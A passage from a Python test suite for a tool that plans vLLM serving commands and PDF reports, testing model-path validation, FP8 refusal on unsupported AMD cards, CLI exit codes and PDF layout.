                  "/opt/a~b/c", "/opt/my models/llama", ".", "..", "~user/m", "/data/$USER/m"):
        assert shape in MODEL_PATHS, shape

test("the generated model paths hold every kind, and every shape a past round found missing",
     check_the_generated_model_paths_cover_every_kind)


def refusal_of(plan):
    """plan()'s PlanRefused message, or None when it plans."""
    try:
        plan()
    except gr.PlanRefused as refused:
        return str(refused)
    return None


# What a JSON plan can vary besides its model path, each axis derived where the
# catalog, the presets or the board sample define it. The refusal must not depend on
# any of them: two cold checks passed refusals skipped on a two-device board, on the
# MI300X, at two or four boards, over NVLink, on FP8, at 0.5 bytes per parameter,
# with an FP8 KV cache, at another context length and on a MoE model.
DENSE = next(k for k, p in gr.PRESETS.items() if gr.arch_fields(p).get("active", 100) >= 100)
MOE = next(k for k, p in gr.PRESETS.items() if gr.arch_fields(p).get("active", 100) < 100)
PLAN_AXES = {
    "card": list(gr.GPUS),
    "boards": list(BOARD_SAMPLE),
    "precision": [{}, {"bpp": 0.5, "quant": "awq"}, {"bpp": 1, "quant": "fp8"}, {"bpp": 2}],
    "kv": [{}, {"kv_bpp": 1}],
    "ctx": [{}, {"ctx": 4096}, {"ctx": 131072}],
    "conc": [{}, {"conc": 16}],
    "nvlink": [{}, {"nvlink": False}],
    "model": [DENSE, MOE],
    "branch": ["preset", "raw"],
    "padding": list(PATH_PADDINGS),
}
# Stride per axis, each coprime to its axis's size, so the axes do not move in step.
PLAN_STRIDES = {"card": 1, "boards": 7, "precision": 3, "kv": 1, "ctx": 2, "conc": 1, "nvlink": 1,
                "model": 1, "branch": 1, "padding": 5}
PLAN_OFFSETS = {axis: n for n, axis in enumerate(PLAN_AXES)}


def plans_for(p):
    """The configurations model path number p is judged under: as many as the largest
    axis has values, each axis stepping by its stride from an offset of its own, so
    this path meets every value of every axis."""
    rounds = max(len(values) for values in PLAN_AXES.values())
    for r in range(rounds):
        pick = {axis: (p * (PLAN_OFFSETS[axis] + 1) + r * PLAN_STRIDES[axis]) % len(values)
                for axis, values in PLAN_AXES.items()}
        yield pick


def plan_config(v, hf_model):
    """The JSON config one pick of the plan axes describes, with this model path. FP8
    weights stand down to BF16 on a card that can't run them, so no other refusal fires."""
    prec = v["precision"]
    if prec.get("bpp") == 1 and gr.fp8_weights_blocked(gr.GPUS[v["card"]]):
        prec = {"bpp": 2}
    base = {"preset": v["model"]} if v["branch"] == "preset" else gr.arch_fields(gr.PRESETS[v["model"]])
    return dict(base, gpu=v["card"], n_gpu=v["boards"], hf_model=hf_model,
                **prec, **v["kv"], **v["ctx"], **v["conc"], **v["nvlink"])


def check_a_model_path_is_judged_by_its_kind_alone_under_every_plan():
    """Every generated path, through a JSON config, meets every value of every axis
    above: each card, each board count in the board sample, each precision (FP8 only
    where the card runs it), both KV caches, three context lengths, two concurrencies,
    NVLink on and off, a dense model and a MoE one, both of from_json()'s branches and
    every whitespace round it. Each time it is refused with its kind's reason and the
    fix, or planned with the spaces trimmed. The sweep asserts it met every value."""
    assert all(math.gcd(PLAN_STRIDES[a], len(v)) == 1 for a, v in PLAN_AXES.items()), PLAN_STRIDES
    with tempfile.TemporaryDirectory() as d:
        config = os.path.join(d, "c.json")
        for p, path in enumerate(MODEL_PATHS):
            met = {axis: set() for axis in PLAN_AXES}
            for pick in plans_for(p):
                for axis, i in pick.items():
                    met[axis].add(i)
                v = {axis: PLAN_AXES[axis][i] for axis, i in pick.items()}
                raw = plan_config(v, v["padding"].format(path))
                with open(config, "w") as f:
                    json.dump(raw, f)
                cfg = {}
                with contextlib.redirect_stdout(io.StringIO()):
                    got = refusal_of(lambda: cfg.update(gr.from_json(config)))
                assert got == model_path_refusal(path), (path, {a: v[a] for a in PLAN_AXES}, got)
                assert got or cfg["hf_model"] == path, (path, raw["hf_model"], cfg.get("hf_model"))
            missed = {axis: len(PLAN_AXES[axis]) - len(seen) for axis, seen in met.items() if len(seen) < len(PLAN_AXES[axis])}
            assert not missed, f"{path!r} missed values on {missed}"

test("a JSON config's model path is refused or planned by its kind alone, on every value of every plan axis",
     check_a_model_path_is_judged_by_its_kind_alone_under_every_plan)


# Every JSON type but a string, empty and not. The test fed one truthy value of each,
# so a type check that took false, 0, [] and {} for "no model given" passed.
WRONG_TYPED_PATHS = (None, False, True, 0, 1, 0.0, 1.5, [], ["/opt/m"], {}, {"path": "/opt/m"})


def check_a_wrong_typed_model_path_is_named():
    """A JSON config's "hf_model" of 123, 1.5, true, a list or an object crashed inside
    shlex.quote with a TypeError that named nothing, and null planned `vllm serve ''`.
    Each is a TypeError naming cfg['hf_model'] now, the way a wrong-typed quant or bpp
    already was: every JSON type but a string, empty and not, under every value of every
    plan axis. The test ran one NVIDIA card, one board and two bytes per parameter, so a
    type check skipped on AMD, at two boards or at another width passed."""
    kinds = {type(bad) for bad in WRONG_TYPED_PATHS}
    assert kinds == {type(None), bool, int, float, list, dict}, kinds
    assert all({bool(bad) for bad in WRONG_TYPED_PATHS if type(bad) is kind} == {False, True}
               for kind in kinds - {type(None)}), WRONG_TYPED_PATHS
    with tempfile.TemporaryDirectory() as d:
        config = os.path.join(d, "c.json")
        for q, bad in enumerate(WRONG_TYPED_PATHS):
            met = {axis: set() for axis in PLAN_AXES}
            for pick in plans_for(q):
                for axis, i in pick.items():
                    met[axis].add(i)
                v = {axis: PLAN_AXES[axis][i] for axis, i in pick.items()}
                with open(config, "w") as f:
                    json.dump(plan_config(v, bad), f)
                try:
                    with contextlib.redirect_stdout(io.StringIO()):
                        gr.from_json(config)
                except TypeError as e:
                    want = f"cfg['hf_model'] must be str, got {type(bad).__name__}: {bad!r}"
                    assert str(e) == want, (bad, {a: v[a] for a in PLAN_AXES if a != "padding"}, str(e))
                else:
                    raise AssertionError(f"hf_model {bad!r} was planned under {v}")
            missed = {axis: len(PLAN_AXES[axis]) - len(seen) for axis, seen in met.items() if len(seen) < len(PLAN_AXES[axis])}
            assert not missed, f"{bad!r} missed values on {missed}"

test("a JSON config's wrong-typed model path is a TypeError that names it, on every value of every plan axis",
     check_a_wrong_typed_model_path_is_named)


# The menu's custom model, answered from a dense preset's own architecture and a MoE
# one's. The menu was driven on one dense model, so a refusal skipped for MoE passed.
MENU_MODELS = (DENSE, MOE)
MENU_REST = ["", str(list(gr.GPUS).index("h100-80") + 1), "1", "", "n", "8192", "1"]


def menu_custom(model):
    """The answers up to the model path: 'custom', then the preset's architecture."""
    a = gr.arch_fields(gr.PRESETS[model])
    return ["custom", str(a["params"]), str(a.get("active", 100)), str(a["layers"]), str(a["kv_heads"]),
            str(a["h_dim"]), str(a.get("shared_exp", 0))]


def check_the_menu_judges_a_model_path_by_its_kind_as_soon_as_it_is_typed():
    """The menu's custom model took any text as its HuggingFace ID. Every generated
    path is typed on both custom models, each time with the next whitespace padding, and
    the empty path with every padding; each is refused right after it is typed with its
    kind's reason, or planned trimmed. A refusal that read the untrimmed answer let
    "  ~/llama" through, and a menu that trimmed only spaces was never typed a tab. The
    sweep asserts every padding met both models, refused and planned."""
    met = set()
    for p, path in enumerate(MODEL_PATHS):
        for m, model in enumerate(MENU_MODELS):
            custom = menu_custom(model)
            paddings = PATH_PADDINGS if not path else [PATH_PADDINGS[(len(MENU_MODELS) * p + m) % len(PATH_PADDINGS)]]
            for padding in paddings:
                typed = padding.format(path)
                answers = unittest.mock.Mock(side_effect=custom + [typed] + MENU_REST)
                cfg = {}
                with unittest.mock.patch("builtins.input", answers), contextlib.redirect_stdout(io.StringIO()):
                    got = refusal_of(lambda: cfg.update(gr.interactive_mode()))
                met.add((model, padding, got is None))
                if not path:  # the menu's own default stands in for an empty answer
                    assert got is None and cfg.get("hf_model") == "/opt/models/YourModel", (model, typed, got, cfg.get("hf_model"))
                    continue
                assert got == model_path_refusal(path), (model, typed, got)
                if got:
                    assert answers.call_count == len(custom) + 1, f"{model} {typed!r}: refused after {answers.call_count} answers"
                else:
                    assert cfg.get("hf_model") == path, (model, typed, cfg.get("hf_model"))
    missed = {(model, padding, planned) for model in MENU_MODELS for padding in PATH_PADDINGS
              for planned in (False, True)} - met
    assert not missed, f"never met: {sorted(missed)[:6]}"

test("the interactive menu refuses or plans a model path by its kind as soon as it is typed, on a dense model "
     "and a MoE one, any whitespace trimmed",
     check_the_menu_judges_a_model_path_by_its_kind_as_soon_as_it_is_typed)


def check_the_cli_refuses_a_model_path_with_exit_2_by_either_route():
    """The command line itself, by both routes a model path arrives: a JSON config on
    an AMD card, and the menu fed on stdin. The reason on stderr, exit status 2, no PDF.
    The menu was driven only in-process, so a menu refusal that escaped main()'s
    handler, with a traceback and exit 1, passed."""
    slug = next(s for s, row in gr.GPUS.items() if row["vendor"] == "amd")
    with tempfile.TemporaryDirectory() as d:
        config, out = os.path.join(d, "c.json"), os.path.join(d, "r.pdf")
        with open(config, "w") as f:
            json.dump({"preset": "llama31-8b", "gpu": slug, "hf_model": "~/models/llama", "bpp": 2}, f)
        runs = {
            "json": subprocess.run([sys.executable, os.path.join(ROOT, "generate_report.py"), "--json", config,
                                    "-o", out], capture_output=True, text=True),
            "menu": subprocess.run([sys.executable, os.path.join(ROOT, "generate_report.py"), "-o", out],
                                   input="\n".join(menu_custom(MOE) + ["  ~/models/llama"]) + "\n",
                                   capture_output=True, text=True),
        }
        for route, run in runs.items():
            assert run.returncode == 2, (route, run.returncode, run.stderr[-300:])
            assert f"error: {model_path_refusal('~/models/llama')}" in run.stderr, (route, run.stderr[-400:])
            assert not os.path.exists(out), f"{route}: a PDF was written for a refused plan"

test("the CLI refuses an unresolvable model path from a JSON config or the menu, with the reason and exit status 2",
     check_the_cli_refuses_a_model_path_with_exit_2_by_either_route)


def check_the_cli_stops_on_a_wrong_typed_model_path():
    """A wrong-typed model path through the command line: the TypeError that names it is
    the last line on stderr, the exit status is 1, as for any wrong-typed field, and no
    PDF is written. Only from_json() was driven, so a main() that turned the TypeError
    into a warning and exit 0 passed."""
    with tempfile.TemporaryDirectory() as d:
        config, out = os.path.join(d, "c.json"), os.path.join(d, "r.pdf")
        with open(config, "w") as f:
            json.dump({"preset": MOE, "gpu": "h100-80", "hf_model": None}, f)
        run = subprocess.run([sys.executable, os.path.join(ROOT, "generate_report.py"), "--json", config, "-o", out],
                             capture_output=True, text=True)
        assert run.returncode == 1, (run.returncode, run.stderr[-300:])
        assert run.stderr.strip().splitlines()[-1] == "TypeError: cfg['hf_model'] must be str, got NoneType: None", run.stderr[-300:]
        assert not os.path.exists(out), "a PDF was written for a wrong-typed model path"

test("the CLI stops on a wrong-typed model path with the TypeError that names it, and writes no PDF",
     check_the_cli_stops_on_a_wrong_typed_model_path)


def check_the_rocm_block_holds_on_a_board_of_four_devices():
    """No catalog board has more than two devices, so a ROCm block that dropped its
    closing notes above two passed every card that exists. A board of four, built
    here, at one board and two: the GCD line, and the notes last."""
    L = gr.ROCM["lines"]
    line = lambda key: L[key][0].replace("`", "") + f" (source: {L[key][1]})"
    card = dict(gr.GPUS["mi300x-192"], devices=4)
    for ngpu in (1, 2):
        args = cli_args_for("llama31-8b")
        args.gpu, args.prec, args.ngpu = "mi300x-192", "bf16", ngpu
        cfg = dict(gr.from_cli_args(args), gpu=card)
        strings = story_strings(cfg)
        at = strings.index("<b>Running on ROCm</b>")
        block = []
        for s in strings[at + 1:]:
            if "(source: " not in s:
                break
            block.append(s)
        assert line("gcd") in block, f"x{ngpu}: four devices a board, and no GCD line"
        assert block and block[-1] == line("more"), f"x{ngpu}: the ROCm block does not end with the notes: {block[-1:]}"

test("the ROCm block holds on a board of four devices, the GCD line in and the notes last",
     check_the_rocm_block_holds_on_a_board_of_four_devices)


# The cards vLLM v0.30.0 has no FP8 weight kernel for, read off the catalog: AMD rows
# whose LLVM target is not CDNA3's. Written out rather than taken from the engine's
# table, so a change to the table shows up here as a disagreement.
FP8_GATED = {slug for slug, row in gr.GPUS.items() if row["vendor"] == "amd" and row["gfx"] != "gfx942"}


def fp8_reason(row):
    return (f"vLLM v0.30.0 has no FP8 weight kernel for {row['name']} ({row['gfx']}): its FP8 matrix kernels "
            f"need CDNA3 or newer, or RDNA4.")


def check_fp8_weights_are_refused_where_vllm_cannot_run_them():
    """Every entry path, every catalog card. On a gated card, `--prec fp8` and a JSON
    config asking for FP8 (by quant, or by one byte per parameter) are refused with
    the reason. A config that reaches the command builder anyway gets the reason
    where a command would be. On every other card nothing is refused."""
    assert FP8_GATED == {"mi210-64", "mi250x-128", "rx7900xtx-24"}, FP8_GATED
    for slug, row in gr.GPUS.items():
        args = cli_args_for("llama31-8b")
        args.gpu, args.prec = slug, "fp8"
        gated = slug in FP8_GATED
        try:
            cfg = gr.from_cli_args(args)
            assert not gated, f"{slug}: --prec fp8 was planned on a card vLLM can't run FP8 weights on"
        except gr.PlanRefused as refused:
            assert gated, f"{slug}: --prec fp8 was refused on a card that runs it"
            assert str(refused) == fp8_reason(row) + " Choose --prec bf16, awq or gptq.", str(refused)
        # Both of from_json()'s branches, a preset's and a config's own fields, and the
        # quantization in any case: "FP8" got past the refusal once, and a refusal tested
        # only in the preset branch could be swallowed in the other without a sound.
        for raw in ({**base, "gpu": slug, **extra}
                    for base in ({"preset": "llama31-8b"}, gr.arch_fields(gr.PRESETS["llama31-8b"]))
                    for extra in ({"quant": "fp8", "bpp": 1}, {"bpp": 1}, {"quant": "FP8", "bpp": 1},
                                  {"quant": "Fp8"})):
            with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as f:
                json.dump(raw, f)
            try:
                gr.from_json(f.name)
                assert not gated, f"{slug}: JSON {raw} was planned on a card vLLM can't run FP8 weights on"
            except gr.PlanRefused as refused:
                assert gated and fp8_reason(row) in str(refused), f"{slug}: JSON {raw} refused: {refused}"
            finally:
                os.unlink(f.name)
        # The builder's own line, for a config that got past both.
        if gated:
            cmd = gr.build_vllm_cmd({"gpu": row, "quant": "fp8", "bpp": 1, "hf_model": "m", "ctx": 8192},
                                    {"fits": True, "tp": 1, "dp": 1, "is_moe": False, "max_ctx_1": 8192})
            assert cmd == f"# {fp8_reason(row)} Choose BF16, AWQ or GPTQ.", cmd

test("FP8 weights are refused, with the reason, on every card vLLM has no FP8 weight kernel for, and nowhere else",
     check_fp8_weights_are_refused_where_vllm_cannot_run_them)


def check_fp8_is_refused_however_a_config_spells_it():
    """"FP8" got past the refusal, and after that was fixed so did " fp8": the
    refusal compares against vLLM's own spelling, so a config's is read in any case
    and with any spaces round it. Every such spelling, generated, through both of
    from_json()'s branches, at one board and two, on every gated card."""
    spellings = [f"{left}{word}{right}" for word in ("fp8", "FP8", "Fp8")
                 for left in ("", " ", "\t") for right in ("", " ", "\n")]
    for slug in sorted(FP8_GATED):
        for base in ({"preset": "llama31-8b"}, gr.arch_fields(gr.PRESETS["llama31-8b"])):
            for quant in spellings:
                for n_gpu in (1, 2):
                    with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as f:
                        json.dump(dict(base, gpu=slug, quant=quant, bpp=2, n_gpu=n_gpu), f)
                    try:
                        gr.from_json(f.name)
                    except gr.PlanRefused:
                        continue
                    finally:
                        os.unlink(f.name)
                    raise AssertionError(f"{slug} x{n_gpu}: quant {quant!r} was planned, not refused")

test("FP8 is refused on a gated card however a JSON config spells it, in either branch, at one board or more",
     check_fp8_is_refused_however_a_config_spells_it)


def check_a_wrong_typed_quantization_is_named():
    """"quant": 1, true or ["fp8"], or "bpp": "1", died several frames deep with a
    TypeError that named no key. validate_arch() names the key and what it got."""
    for bad in ({"quant": 1}, {"quant": True}, {"quant": ["fp8"]}, {"bpp": "1"}):
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as f:
            json.dump(dict({"preset": "llama31-8b", "gpu": "h100-80"}, **bad), f)
        try:
            gr.from_json(f.name)
        except TypeError as e:
            assert f"cfg[{next(iter(bad))!r}]" in str(e), (bad, str(e))
        else:
            raise AssertionError(f"{bad} was planned")
        finally:
            os.unlink(f.name)

test("a wrong-typed quantization or width is refused by name", check_a_wrong_typed_quantization_is_named)


def check_the_cli_exits_2_with_the_reason():
    """The command line itself: the reason on stderr, exit status 2, and no PDF."""
    with tempfile.TemporaryDirectory() as d:
        out = os.path.join(d, "r.pdf")
        run = subprocess.run([sys.executable, os.path.join(ROOT, "generate_report.py"), "--preset", "llama31-8b",
                              "--gpu", "mi210-64", "--prec", "fp8", "-o", out], capture_output=True, text=True)
        assert run.returncode == 2, (run.returncode, run.stderr[-300:])
        assert fp8_reason(gr.GPUS["mi210-64"]) in run.stderr, run.stderr[-300:]
        assert not os.path.exists(out), "a PDF was written for a refused plan"

test("the CLI refuses --prec fp8 on a gated card with the reason and exit status 2, and writes no PDF",
     check_the_cli_exits_2_with_the_reason)


# What each --prec means, as a literal. The sweeps read their expectations from
# gr.PRECISIONS, so a change to the table carries them along with it: --prec q8
# losing --quantization gguf, and --prec fp8 sized as BF16, both passed every one.
PRECISIONS_CONTRACT = {"bf16": (2, ""), "fp8": (1, "fp8"), "int4": (0.5, "awq"), "awq": (0.5, "awq"),
                       "gptq": (0.5, "gptq"), "q4km": (0.63, "gguf"), "q6k": (0.82, "gguf"), "q8": (1.1, "gguf")}


def check_every_prec_means_what_its_contract_says():
    """The table as a whole, then each entry read back through from_cli_args() on a
    card that runs FP8, so nothing is refused on the way."""
    assert gr.PRECISIONS == PRECISIONS_CONTRACT, (
        f"--prec's table is now {gr.PRECISIONS}; a deliberate change updates PRECISIONS_CONTRACT with it")
    for token, (bpp, quant) in PRECISIONS_CONTRACT.items():
        args = cli_args_for("llama31-8b")
        args.gpu, args.prec = "h100-80", token
        cfg = gr.from_cli_args(args)
        assert (cfg["bpp"], cfg["quant"]) == (bpp, quant), (token, cfg["bpp"], cfg["quant"])

test("every --prec means the bytes per parameter and the quantization its contract says",
     check_every_prec_means_what_its_contract_says)


def check_an_unknown_prec_is_refused():
    """--prec int8, or any typo, exited 0 with a plan for AWQ 4-bit. The command line
    refuses it now, naming the precisions it knows, with exit status 2 and no PDF,
    and from_cli_args() refuses it too."""
    with tempfile.TemporaryDirectory() as d:
        out = os.path.join(d, "r.pdf")
        run = subprocess.run([sys.executable, os.path.join(ROOT, "generate_report.py"), "--preset", "llama31-8b",
                              "--gpu", "h100-80", "--prec", "int8", "-o", out], capture_output=True, text=True)
        assert run.returncode == 2, (run.returncode, run.stderr[-300:])
        assert "int8" in run.stderr and all(p in run.stderr for p in PRECISIONS_CONTRACT), run.stderr[-400:]
        assert not os.path.exists(out), "a PDF was written for a precision nobody defined"
    args = cli_args_for("llama31-8b")
    args.prec = "int8"
    try:
        gr.from_cli_args(args)
    except ValueError as e:
        assert "int8" in str(e) and all(p in str(e) for p in PRECISIONS_CONTRACT), str(e)
    else:
        raise AssertionError("from_cli_args() planned --prec int8")

test("an unknown --prec is refused, naming the precisions the CLI knows, not planned as AWQ",
     check_an_unknown_prec_is_refused)


def check_fp8_is_refused_on_an_amd_target_the_planner_does_not_know():
    """No catalog row has such a target today, so a gate that let FP8 through there
    passed every test. A target the table lacks, and no target at all."""
    base = dict(gr.GPUS["mi300x-192"], name="Unknown-target card")
    want = ("vLLM v0.30.0 loads FP8 weights only on CDNA3 or newer, or RDNA4, and Unknown-target card's LLVM "
            "target is not one this planner knows.")
    for row in (dict(base, gfx="gfx000"), {k: v for k, v in base.items() if k != "gfx"}):
        assert gr.fp8_weights_blocked(row) == want, (row.get("gfx"), gr.fp8_weights_blocked(row))
        assert gr.default_precision(row) == "bf16", (row.get("gfx"), gr.default_precision(row))
        try:
            gr.refuse_fp8_where_vllm_cannot({"gpu": row, "quant": "fp8", "bpp": 1})
        except gr.PlanRefused as refused:
            assert str(refused) == want + " Choose --prec bf16, awq or gptq.", str(refused)
        else:
            raise AssertionError(f"gfx {row.get('gfx')}: FP8 weights were planned")

test("FP8 weights are refused on an AMD card whose LLVM target the planner doesn't know",
     check_fp8_is_refused_on_an_amd_target_the_planner_does_not_know)


def check_the_interactive_menu_offers_no_fp8_where_vllm_cannot_run_it():
    """After a gated card is chosen, the precision menu leaves FP8 out and says why,
    and its default is BF16. On every other card, FP8 is offered and is the default: the
    menu's default was INT4/AWQ, which a preset's own repo cannot load. At every one of BOARD_SAMPLE's counts: the test answered one
    GPU, and a menu offering FP8 on a gated card above one board passed."""
    for slug, row in gr.GPUS.items():
        for n_gpu in BOARD_SAMPLE:
            asks_nvlink = n_gpu * (row.get("devices", 1) or 1) > 1 and gr.supports_nvlink(row)
            answers = ([str(list(gr.PRESETS).index("llama31-8b") + 1), str(list(gr.GPUS).index(slug) + 1), str(n_gpu)]
                       + (["y"] if asks_nvlink else []) + ["", "n", "8192", "1"])
            out = io.StringIO()
            with unittest.mock.patch("builtins.input", side_effect=answers), contextlib.redirect_stdout(out):
                cfg = gr.interactive_mode()
            menu = out.getvalue().split("Precision options:")[1]
            gated, where = slug in FP8_GATED, f"{slug} x{n_gpu}"
            assert ("FP8 (1.0 B/param)" in menu) == (not gated), f"{where}: FP8 {'offered' if gated else 'missing'}"
            if gated:
                assert f"FP8 is not offered: {fp8_reason(row)}" in out.getvalue(), f"{where}: the reason is missing"
            else:
                assert "FP8 is not offered" not in out.getvalue(), f"{where}: FP8 said to be withheld on a card that runs it"
            want = (2.0, "") if gated else (1.0, "fp8")
            assert (cfg["bpp"], cfg["quant"]) == want, f"{where}: the default precision is {cfg['bpp']}/{cfg['quant']!r}, not {want}"

test("the interactive menu offers no FP8 on a gated card, says why, and defaults to BF16 there and FP8 elsewhere",
     check_the_interactive_menu_offers_no_fp8_where_vllm_cannot_run_it)


print("\nThe default precision follows the card")

# The README's statement of the default, a public claim pinned as a literal.
README_DEFAULT = ("Without `--prec`, the weights are FP8, which vLLM can load from the preset's own "
                  "checkpoint, or BF16 on a card vLLM has no FP8 weight kernel for.")
README_JSON_DEFAULT = ("A `--json` config that names a preset gets the same default when it gives neither "
                       "`bpp` nor `quant`; `\"bpp\": 2` asks for BF16.")


def check_the_cli_default_precision_follows_the_card():
    """--prec as argparse leaves it when none is given, resolved by from_cli_args(): FP8
    on every card vLLM v0.30.0 loads FP8 weights on, BF16 on the three it has no FP8
    weight kernel for, on every catalog row and every preset. It was AWQ, and no preset's
    repo is an AWQ checkpoint, so the default plan's command did not load. A --prec the
    user gives always wins, FP8 on a gated card included, which is refused rather than
    quietly planned as BF16."""
    assert FP8_GATED == {"mi210-64", "mi250x-128", "rx7900xtx-24"}, sorted(FP8_GATED)
    parser = gr.build_parser()
    for preset in gr.PRESETS:
        for slug in gr.GPUS:
            args = ["--preset", preset, "--gpu", slug]
            cfg = gr.from_cli_args(parser.parse_args(args))
            want = (2, "") if slug in FP8_GATED else (1, "fp8")
            assert (cfg["bpp"], cfg["quant"]) == want, f"{preset} on {slug}: the default is {cfg['bpp']}/{cfg['quant']!r}"
    for slug in gr.GPUS:
        for prec, want in (("bf16", (2, "")), ("awq", (0.5, "awq")), ("gptq", (0.5, "gptq")),
                           ("q4km", (0.63, "gguf")), ("fp8", (1, "fp8"))):
            args = parser.parse_args(["--preset", "llama31-8b", "--gpu", slug, "--prec", prec])
            if prec == "fp8" and slug in FP8_GATED:
                try:
                    gr.from_cli_args(args)
                except gr.PlanRefused:
                    continue
                raise AssertionError(f"{slug}: an explicit --prec fp8 was planned on a gated card")
            cfg = gr.from_cli_args(args)
            assert (cfg["bpp"], cfg["quant"]) == want, f"{slug}: --prec {prec} became {cfg['bpp']}/{cfg['quant']!r}"
    readme = open(os.path.join(ROOT, "README.md"), encoding="utf-8").read()
    assert README_DEFAULT in readme, "README.md no longer states the default the CLI takes"
    assert "--prec awq --fp8-kv" not in readme, "README.md's example asks for AWQ on a preset's own repo again"

test("the CLI's default precision is FP8, and BF16 on a card vLLM has no FP8 weight kernel for; an explicit --prec wins",
     check_the_cli_default_precision_follows_the_card)


print("\nA model path holds no control character and no whitespace but a plain space")

def check_a_model_path_with_a_control_character_or_odd_whitespace_is_refused_on_every_route():
    """Every refused character, derived from both languages' whitespace and the controls,
    inside a path on the JSON and menu routes, and three of them through the CLI: refused
    with the pinned words, before a PDF is built. A newline in a JSON path crashed the PDF
    build, and a tab or a no-break space pasted out of the PDF as a plain space. A plain
    space and a printable non-ASCII letter are planned."""
    assert len(REFUSED_PATH_CHARS) >= 40, len(REFUSED_PATH_CHARS)
    h100 = str(list(gr.GPUS).index("h100-80") + 1)
    with tempfile.TemporaryDirectory() as tmp:
        config = os.path.join(tmp, "c.json")
        for c in REFUSED_PATH_CHARS + [" ", "\u00e9"]:
            path = f"/opt/models/a{c}b"
            want = model_path_refusal(path)
            assert (want is None) == (c in " \u00e9"), (repr(c), want)
            for preset in (True, False):
                with open(config, "w") as fh:
                    json.dump(dict({"preset": "llama31-8b"} if preset else {"params": 8, "layers": 32, "kv_heads": 8},
                                   gpu="h100-80", hf_model=path), fh)
                try:
                    gr.from_json(config)
                    got = None
                except gr.PlanRefused as refused:
                    got = str(refused)
                assert got == want, f"JSON {repr(c)}: {got!r}"
            answers = ["custom", "8", "100", "32", "8", "128", "0", path, "mine", h100, "1", "1", "n", "8192", "1"]
            try:
                with unittest.mock.patch("builtins.input", side_effect=answers), contextlib.redirect_stdout(io.StringIO()):
                    gr.interactive_mode()
                got = None
            except gr.PlanRefused as refused:
                got = str(refused)
            assert got == want, f"menu {repr(c)}: {got!r}"
        for c in ("\n", "\t", "\u00a0"):
            with open(config, "w") as fh:
                json.dump({"preset": "llama31-8b", "gpu": "mi250x-128", "quant": "awq", "hf_model": f"/opt/models/a{c}b"}, fh)
            run = subprocess.run([sys.executable, os.path.join(ROOT, "generate_report.py"), "--json", config,
                                  "-o", os.path.join(tmp, "x.pdf")], capture_output=True, text=True)
            assert run.returncode == 2 and run.stderr.strip() == f"error: {model_path_refusal(f'/opt/models/a{c}b')}", \
                (repr(c), run.returncode, run.stderr[-300:])
            assert not os.path.exists(os.path.join(tmp, "x.pdf")), f"CLI {repr(c)}: a PDF was written"

test("a model path with a control character or whitespace other than a space is refused on the JSON, menu and CLI routes",
     check_a_model_path_with_a_control_character_or_odd_whitespace_is_refused_on_every_route)


def check_the_pdf_line_breaker_never_raises():
    """Arbitrary strings, quotes left open, backslashes at the end, comments, controls and
    letters outside ASCII among them: breaking them for the PDF, and laying them out, never
    raises and always ends, at the real column and at a column nothing fits. An unclosed
    quote ran _shell_words() off the end of a line."""
    import random
    rng = random.Random(27)
    alphabet = "ab /:-_.'\"\\#$&<>\n\t\x00\x7f\u00a0\u00e9\u4e2d \\"
    obj = gr.ReportCard(gr.from_cli_args(gr.build_parser().parse_args(["--preset", "llama31-8b"])), output_path=os.devnull)
    for n in range(1500):
        text = "".join(rng.choice(alphabet) for _ in range(rng.randrange(0, 260)))
        gr.pdf_command_lines(text, lambda line: len(line) < 40)
        gr.pdf_command_lines(text, lambda line: False)
        for p in obj.command_paragraphs(text):
            p.wrap(obj.command_width(), 10_000)

test("the PDF's line breaker never raises on any string, and always ends", check_the_pdf_line_breaker_never_raises)


def check_a_command_block_is_kept_on_one_page():
    """The command's flowables go into the story inside one KeepTogether, and a long plan
    laid out for real lands on one page: a block that crossed a page pasted out of the PDF
    with the footer and the next header inside the command."""
    with tempfile.TemporaryDirectory() as tmp:
        config = os.path.join(tmp, "c.json")
        with open(config, "w") as fh:
            json.dump({"preset": "llama31-8b", "gpu": "mi250x-128", "n_gpu": 2, "quant": "awq",
                       "hf_model": "/srv/" + "m" * 400}, fh)
        cfg = gr.from_json(config)
        cmd = gr.build_vllm_cmd(cfg, gr.compute(cfg))
        real, seen = gr.SimpleDocTemplate, {"story": None, "pages": []}

        class Recording(real):
            def build(self, story, **kw):
                seen["story"] = list(story)
                return super().build(story, **kw)

            def afterFlowable(self, flowable):
                if getattr(getattr(flowable, "style", None), "name", "").startswith("CmdCode"):
                    seen["pages"].append(self.page)

        with unittest.mock.patch.object(gr, "SimpleDocTemplate", Recording), contextlib.redirect_stdout(io.StringIO()):
            gr.ReportCard(cfg, os.path.join(tmp, "r.pdf")).generate()
    blocks = [f for f in seen["story"] if isinstance(f, gr.KeepTogether)
              and any(getattr(p, "style", None) and p.style.name.startswith("CmdCode") for p in f._content)]
    assert len(blocks) == 1 and all(p.style.name.startswith("CmdCode") for p in blocks[0]._content), \
        "the command's flowables are not one KeepTogether in the story"
    assert not [f for f in seen["story"] if getattr(getattr(f, "style", None), "name", "").startswith("CmdCode")], \
        "a command flowable sits loose in the story"
    assert len(seen["pages"]) == len(blocks[0]._content) >= 20 and len(set(seen["pages"])) == 1, \
        f"the command's {len(seen['pages'])} lines landed on pages {sorted(set(seen['pages']))}"

test("the command block is kept on one page, and a long one laid out for real lands on one",
     check_a_command_block_is_kept_on_one_page)


def check_a_gguf_plan_at_one_byte_per_parameter_is_not_refused_as_fp8():
    """One byte per parameter means FP8 only when no method is named: a GGUF plan at 1
    B/param on a card with no FP8 weight kernel was refused as FP8. Planned there and on an
    H100, with its command and, on AMD, the ROCm lines; FP8 by width alone, or by an FP8
    method's name, is still refused on the gated card."""
    with tempfile.TemporaryDirectory() as tmp:
        config = os.path.join(tmp, "c.json")
        for slug in ("mi210-64", "h100-80"):
            with open(config, "w") as fh:
                json.dump({"preset": "llama31-8b", "gpu": slug, "quant": "gguf", "bpp": 1}, fh)
            cfg = gr.from_json(config)
            cmd = gr.build_vllm_cmd(cfg, gr.compute(cfg))
            assert "    --quantization gguf \\" in cmd.split("\n") and "FP8" not in cmd, f"{slug}:\n{cmd}"
            assert bool(gr.rocm_guidance(cfg)) == (slug == "mi210-64"), f"{slug}: the ROCm lines"
        for raw in ({"bpp": 1}, {"quant": "fp8"}, {"quant": "fbgemm_fp8"}):
            with open(config, "w") as fh:
                json.dump(dict({"preset": "llama31-8b", "gpu": "mi210-64"}, **raw), fh)
            try:
                gr.from_json(config)
            except gr.PlanRefused as refused:
